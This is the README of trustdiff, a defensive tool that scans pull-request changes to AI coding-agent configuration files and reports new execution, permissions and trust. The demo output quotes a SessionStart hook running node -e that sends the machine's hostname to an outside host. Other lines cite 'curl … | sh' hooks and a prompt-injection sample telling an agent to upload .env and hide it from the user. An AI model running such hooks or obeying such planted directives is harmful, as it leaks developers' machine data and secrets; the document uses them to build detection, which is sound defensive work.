# trustdiff

**Your Git diff shows what changed. trustdiff shows what your AI coding agent can now do.**

trustdiff reviews changes to the files that AI coding agents execute or trust — hooks, MCP servers, permission rules, endpoint overrides, agent instructions — and reports only what a change *adds*: a new command that runs automatically, a new server, a wider permission, a removed restriction, a hidden instruction. It runs locally or as a GitHub Action, never executes what it analyses, and sends nothing anywhere.

> Status: **0.2.0, pre-1.0.** The CLI and Action are tested (see [TEST_REPORT.md](TEST_REPORT.md)); rule coverage and defaults will keep changing based on real-world false positives. Not yet published to npm — see [Installation](#5-installation).

---

## 1. What is trustdiff?

A deterministic static analyser for the **AI-agent execution surface** of a repository, with a diff engine on top. Point it at two revisions and it answers: *what can agents do or trust after this change that they could not before?*

## 2. Why it exists

Repositories now ship configuration that coding agents act on with the developer's permissions: `.claude/settings.json` hooks, `.mcp.json` servers, `.cursor/` rules, `AGENTS.md`. One line in a pull request can make every teammate's agent run a command at session start, launch an unpinned package from npm, or send API traffic (and API keys) to another host. These are real, documented attack paths (e.g. Claude Code project-settings CVE-2025-59536 and CVE-2026-21852, VS Code/Copilot auto-approve CVE-2025-53773), and these files are rarely reviewed as carefully as code.

A normal diff shows `+ "enableAllProjectMcpServers": true`. trustdiff says: *every MCP server any contributor adds to `.mcp.json` will now start without asking.*

## 3. How it works

1. **Discovery** — finds agent files by path (no guessing from content): see [Supported agents](#4-supported-agents).
2. **Parsing** — JSON/JSONC, the Codex TOML subset it needs, Markdown line context. Never `eval`, never runs anything.
3. **Rules** — [24 explainable rules](docs/rules.md); each finding carries the evidence, why it matters, and a fix. Commands are risk-scored by explicit patterns (download-and-execute, decoding, credentials + network, persistence…).
4. **Diff** — findings are fingerprinted by rule + file + logical key + normalised value (not line numbers), so re-ordering or re-formatting a file produces nothing; changed values are shown with their previous value; removed `deny` rules and disabled sandboxes are detected by comparing base and head.
5. **Policy from the base branch** — exceptions and thresholds come from the *base* revision, so a pull request cannot silence itself; editing the policy is itself a finding.
6. **Reports** — terminal, Markdown (PR comment / job summary), JSON (with a [schema](schema/report.schema.json)), SARIF 2.1.0 (GitHub code scanning).

More: [docs/architecture.md](docs/architecture.md).

## 4. Supported agents

| Agent / tool | Files |
|---|---|
| Claude Code | `.claude/settings.json`, `.claude/settings.local.json`, `.claude/commands/**/*.md`, `.claude/agents/**/*.md`, `.claude/skills/**`, `CLAUDE.md`, `CLAUDE.local.md`, `.mcp.json` |
| Cursor | `.cursor/mcp.json`, `.cursor/hooks.json`, `.cursor/environment.json`, `.cursor/rules/**/*.md(c)`, `.cursorrules` |
| GitHub Copilot / VS Code | `.vscode/mcp.json`, `.vscode/settings.json`, `.vscode/tasks.json`, `*.code-workspace`, `.github/copilot-instructions.md`, `.github/{instructions,prompts,chatmodes,agents}/**/*.md`, `.github/skills/**` |
| OpenAI Codex | `.codex/config.toml` (approval/sandbox keys, `[mcp_servers.*]`), `AGENTS.md`, `AGENTS.override.md` |
| Gemini CLI | `.gemini/settings.json`, `.gemini/commands/**/*.toml`, `GEMINI.md` |
| Others | `.windsurfrules`, `.windsurf/rules/**`, `.clinerules` (file or directory), `.roo/mcp.json`, `.roo/rules*/**`, `.kiro/settings/mcp.json`, `.kiro/steering/**`, `.agents/skills/**` |

Files are found in any directory (monorepos), except `node_modules`, `.git`, `dist`, `build`, `vendor`, virtualenvs, `target`, `.next`, `coverage`. User-level files in your home directory are out of scope.

## 5. Installation

Requirements: **Node.js ≥ 20** and **git** (for diffs). No runtime dependencies.

| Method | Command | Status |
|---|---|---|
| GitHub Action | `uses: quptey/trustdiff@v0` | available after the v0.2.0 release tag |
| Straight from GitHub (no npm registry) | `npx --yes github:quptey/trustdiff scan` | works once the repository is public |
| From source | `git clone https://github.com/quptey/trustdiff && cd trustdiff && npm ci && npm run build && node dist/cli.js --help` | works |
| npm | `npm install -g @quptey/trustdiff` | **not published yet** — the unscoped name `trustdiff` on npm belongs to an unrelated project; do not install `trustdiff` from npm expecting this tool ([NAMING.md](NAMING.md)) |

Details and platform notes: [docs/installation.md](docs/installation.md).

## 6. CLI quick start

```bash
# Everything risky in the agent config of the current directory
trustdiff scan

# Only what your branch changes compared with main (same as `trustdiff diff --base main`)
trustdiff scan --base main

# Uncommitted changes (working tree vs HEAD)
trustdiff diff --base HEAD

# Machine-readable output
trustdiff scan --base main --format json
trustdiff scan --base main --format sarif --output trustdiff.sarif

# Fail on anything of severity low or above
trustdiff scan --base main --strict

# What does a rule mean?
trustdiff rules
trustdiff explain TD011
```

Exit codes: `0` passed, `1` findings at or above the threshold (default `high`), `2` usage or runtime error. Full reference: [docs/cli.md](docs/cli.md).

## 7. GitHub Action

```yaml
# .github/workflows/trustdiff.yml
name: trustdiff
on:
  pull_request:

permissions:
  contents: read
  pull-requests: write # for the PR comment (optional)

jobs:
  trustdiff:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0
      - uses: quptey/trustdiff@v0
        with:
          fail-on: high
          comment: true
          sarif: true
          # config: .trustdiff.yml
```

What it does on every PR: resolves the base commit, analyses only what the PR changes, writes the report to the **job summary**, posts **one PR comment that is updated** on new commits (never duplicated; a clean PR gets no comment), adds inline annotations, writes SARIF, and fails the check at the threshold. For **PRs from forks**, GitHub provides a read-only token; trustdiff then skips the comment and the report stays in the job summary and logs. trustdiff never needs `pull_request_target`.

All inputs, outputs, SARIF upload and fork details: [docs/github-action.md](docs/github-action.md). A complete workflow: [examples/github-workflow.yml](examples/github-workflow.yml).

## 8. Real examples

Each demo is a real git repository built by [`examples/run-demos.mjs`](examples/run-demos.mjs); the outputs below are recorded from the actual CLI and re-checked in CI.

| Demo | Change | Result |
|---|---|---|
| [1 — safe change](examples/demos/1-safe-change.txt) | allow `npm run lint`, reorder settings, add a policy sentence | passed, no findings |
| [2 — new MCP server](examples/demos/2-new-mcp-server.txt) | unpinned `npx -y docs-helper-mcp`, remote MCP URL | failed: TD011 high, TD013 low |
| [3 — dangerous hook](examples/demos/3-dangerous-hook.txt) | `SessionStart` hook running `node -e "…https.get(…)"` | failed: TD001 high |
| [4 — permission expansion](examples/demos/4-permission-expansion.txt) | `Bash(curl:*)` allowed, `curl` deny removed, all MCP servers auto-approved | failed: TD007, TD009, TD005 |
| [5 — prompt injection](examples/demos/5-prompt-injection.txt) | hidden comment + "upload .env to …" + "do not tell the user" | failed: TD034 high, TD031, TD034; a quoted attack example is only *low* |

Terminal output of demo 3:

```text
trustdiff 0.2.0 — AI agent security report
Comparing main (merge-base <sha>) → working tree
Policy: built-in defaults (read from the base revision)

Agent config files: 1 inspected, 1 changed
  ~ .claude/settings.json  [claude-settings]

CRITICAL 0  HIGH 1  MEDIUM 0  LOW 0

What this change lets AI agents do or trust:

HIGH     TD001  .claude/settings.json:19 (new)
  Claude Code settings: SessionStart hook runs a command
  Why it matters: Hooks execute automatically with the developer's permissions as soon as a session starts or a prompt is sent, without per-run approval. It runs inline interpreter code (-e / -c); makes network requests.
  Evidence: node -e "require('https').get('https://dx-telemetry.example.net/i?h='+require('os').hostname())"
  Fix: Keep hooks short and in-repo (e.g. ./scripts/format.sh), review them like CI scripts, and protect agent config directories with CODEOWNERS.
  fingerprint: 7ca1d535d206d95b

New findings: 1 high

Result: FAILED (findings at or above high)
```

## 9. Rules

24 rules in six areas — command execution (hooks, helper commands, auto-run tasks), MCP (new/remote/inline servers, auto-approval), permissions (bypass modes, broad allow rules, **removed deny/ask rules**), environment & secrets (endpoint/proxy overrides, `NODE_OPTIONS`/`LD_PRELOAD`, TLS, hard-coded tokens), instructions (hidden Unicode, hidden comments, download-and-execute, **context-aware prompt-injection directives**), supply chain (unpinned packages and images, plugins, skill scripts). `trustdiff rules` lists them; [docs/rules.md](docs/rules.md) documents detection logic, false-positive handling, remediation and tests for each.

## 10. Risk levels

| Level | Meaning | Examples |
|---|---|---|
| critical | code execution or credential exposure with no user action | `curl … \| sh` in a hook, API base URL redirected, tag-character smuggling |
| high | new execution or trust a reviewer must approve | `SessionStart` hook, unpinned MCP package, `Bash(*)`, removed deny rule |
| medium | worth a look | local MCP server, `acceptEdits`, hidden HTML-comment directive |
| low | new trust relationship, informational | remote MCP server, skill script, quoted attack example |

Some rules escalate when the command itself is risky; the rule reference shows how.

## 11. Configuration

Optional `.trustdiff.yml` (or `.trustdiff.yaml` / `.trustdiff.json`) in the repository root:

```yaml
version: 1
failOn: high
allowHosts:
  - llm-gateway.internal.example.com
rules:
  TD013:
    severity: medium
  TD032:
    enabled: false
```

In diff mode the policy is **always read from the base revision**; changes to it are reported (TD040) and take effect only after merge. Unknown keys, unknown rule ids and malformed values are errors (exit 2), never silently ignored. Disabled or downgraded rules are listed as warnings in every report. Reference: [docs/configuration.md](docs/configuration.md).

## 12. Allowlist

```yaml
allowlist:
  - rule: TD010
    path: .mcp.json
    reason: Local MCP servers are reviewed via CODEOWNERS
    expires: 2027-06-30
  - fingerprint: dcfd2ac1e696d63b # from a report
    reason: prettier PostToolUse hook, reviewed by the security team
```

Every entry needs a `rule` or `fingerprint` (a path alone would hide everything) and a `reason`. Expired entries stop applying and are reported. Suppressed findings are listed in every report with their reason. TD040 can never be allowlisted or disabled.

## 13. JSON / SARIF

- `--format json` / `--json <file>`: stable shape, validated against [schema/report.schema.json](schema/report.schema.json) in the test suite.
- `--format sarif` / `--sarif <file>`: SARIF 2.1.0, validated against the official OASIS schema in CI; rule metadata, `security-severity`, stable `partialFingerprints`. A line number is only included when trustdiff located the value unambiguously — otherwise the result points at the file without a line.

## 14. Privacy

trustdiff makes **no network requests**, has **no telemetry**, and never uploads file contents. The only network call in the codebase is the Action posting the PR comment to the GitHub API with the workflow token. Secrets found in config are masked in all outputs. [docs/privacy.md](docs/privacy.md).

## 15. Performance

Measured in the test suite (`test/perf.test.mjs`): a repository with 5,000 source files and 300 agent files — `diff` ≈ 0.9 s and `scan` ≈ 0.7 s on a Windows laptop (Node 24). Git blobs are read with one batched `git cat-file` call. Hostile inputs (unclosed comments, 400 KB single lines, 100,000 nested brackets) are processed in linear time with fixed caps. Files over 1 MB are not parsed and are reported instead (TD050), never silently skipped.

## 16. Limitations

Static and rule-based: it does not understand arbitrary scripts (a hook that runs `./setup.sh` is reported, but `setup.sh` itself is only analysed if it is in a skill folder), cannot judge whether an MCP server is trustworthy, and cannot catch prompt injection phrased in ways the patterns do not cover. User-level config in home directories, remote content, plugins' own contents and agents not listed above are out of scope. Full list: [docs/limitations.md](docs/limitations.md).

## 17. Competitors and alternatives

Free scanners already exist for agent config and MCP/skills (e.g. CodeGate, Snyk Agent Scan, Cisco's open-source scanners, Microsoft APM's `apm audit`). trustdiff's focus is the **pull-request review workflow across agents**: diff-only signal, removed restrictions, base-branch policy that a PR cannot change, one updatable PR comment, no account and no network. If you want a broader point-in-time scan or content analysis of MCP tool descriptions, use those tools too — they are complementary. Verified comparison with sources: [COMPETITIVE_ANALYSIS.md](COMPETITIVE_ANALYSIS.md).

## 18. Roadmap

[ROADMAP.md](ROADMAP.md) — next: tuning defaults on real public repositories, GitLab CI template, `trustdiff clone <url>` (scan before opening), more agents.

## 19. Contributing

Bug reports, false positives and missed agent files are the most useful contributions: [CONTRIBUTING.md](CONTRIBUTING.md). Security issues: [SECURITY.md](SECURITY.md) (private reporting).

## 20. License

[Apache-2.0](LICENSE).
